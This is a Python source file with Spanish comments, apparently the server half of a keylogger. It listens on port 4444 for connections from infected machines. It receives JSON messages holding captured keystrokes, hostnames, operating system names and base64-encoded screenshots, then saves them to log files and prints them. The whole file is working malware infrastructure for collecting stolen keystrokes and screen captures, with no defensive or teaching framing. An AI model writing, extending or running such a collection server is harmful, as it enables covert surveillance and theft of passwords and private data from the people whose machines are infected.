#!/usr/bin/env python3
# keylogger_server.py - Servidor con conexiones persistentes

import socket
import threading
import json
import os
import base64
from datetime import datetime

class KeyloggerServer:
    def __init__(self, host='0.0.0.0', puerto=4444):
        self.host = host
        self.puerto = puerto
        self.running = True
        self.callback_tecla = None
        self.callback_captura = None
        self.server_socket = None
        
        # Crear carpetas
        os.makedirs("logs/keylogger", exist_ok=True)
        os.makedirs("logs/keylogger/capturas", exist_ok=True)
    
    def set_callbacks(self, callback_tecla, callback_captura=None):
        self.callback_tecla = callback_tecla
        self.callback_captura = callback_captura
    
    def guardar_tecla(self, datos, addr):
        hostname = datos.get('hostname', 'desconocido')
        contenido = datos.get('contenido', '')
        timestamp = datos.get('timestamp', datetime.now().isoformat())
        sistema = datos.get('sistema', 'desconocido')
        
        with open("logs/keylogger/teclas_recibidas.txt", "a", encoding='utf-8') as f:
            f.write(f"\n[{timestamp}] {hostname} ({sistema}) [{addr[0]}]:\n")
            f.write(contenido)
            f.write("\n")
            f.flush()
        
        if self.callback_tecla:
            self.callback_tecla(hostname, contenido, timestamp, sistema)
        
        print(f"[+] {hostname}: {contenido[:50]}...")
    
    def guardar_captura(self, datos, addr):
        hostname = datos.get('hostname', 'desconocido')
        nombre = datos.get('nombre', f"captura_{datetime.now().strftime('%Y%m%d_%H%M%S')}.png")
        img_base64 = datos.get('imagen_base64', '')
        timestamp = datos.get('timestamp', datetime.now().isoformat())
        
        if img_base64:
            imagen_data = base64.b64decode(img_base64)
            ruta = os.path.join("logs/keylogger/capturas", f"{hostname}_{nombre}")
            with open(ruta, 'wb') as f:
                f.write(imagen_data)
            
            print(f"[📸] Captura guardada: {ruta}")
            
            if self.callback_captura:
                self.callback_captura(hostname, ruta, timestamp)
    
    def manejar_cliente(self, conn, addr):
        print(f"[+] Cliente conectado: {addr}")
        buffer = b''
        
        try:
            while self.running:
                try:
                    conn.settimeout(5)
                    datos_raw = conn.recv(65536 * 10)
                    if not datos_raw:
                        break
                    
                    buffer += datos_raw
                    try:
                        datos = json.loads(buffer.decode('utf-8'))
                        buffer = b''
                        tipo = datos.get('tipo', '')
                        
                        if tipo == 'teclas':
                            self.guardar_tecla(datos, addr)
                        elif tipo == 'captura':
                            self.guardar_captura(datos, addr)
                    except json.JSONDecodeError:
                        continue
                        
                except socket.timeout:
                    continue
                except Exception as e:
                    print(f"Error: {e}")
                    break
        except Exception as e:
            print(f"Error en cliente {addr}: {e}")
        finally:
            conn.close()
            print(f"[-] Cliente desconectado: {addr}")
    
    def start(self):
        try:
            self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server_socket.bind((self.host, self.puerto))
            self.server_socket.listen(5)
            
            print(f"[*] Servidor Keylogger escuchando en {self.host}:{self.puerto}")
            print(f"[*] Las capturas se guardan en: logs/keylogger/capturas/")
            
            while self.running:
                try:
                    self.server_socket.settimeout(1)
                    conn, addr = self.server_socket.accept()
                    hilo = threading.Thread(target=self.manejar_cliente, args=(conn, addr))
                    hilo.daemon = True
                    hilo.start()
                except socket.timeout:
                    continue
        except Exception as e:
            print(f"[!] Error: {e}")
        finally:
            if self.server_socket:
                self.server_socket.close()
    
    def stop(self):
        self.running = False
        if self.server_socket:
            try:
                self.server_socket.close()
            except:
                pass
        print("[*] Servidor Keylogger detenido")

if __name__ == "__main__":
    servidor = KeyloggerServer()
    
    def mostrar_tecla(host, tecla, ts, sistema):
        print(f"[{ts}] {host} ({sistema}): {tecla[:50]}")
    
    def mostrar_captura(host, ruta, ts):
        print(f"[📸] {ts} {host}: {ruta}")
    
    servidor.set_callbacks(mostrar_tecla, mostrar_captura)
    servidor.start()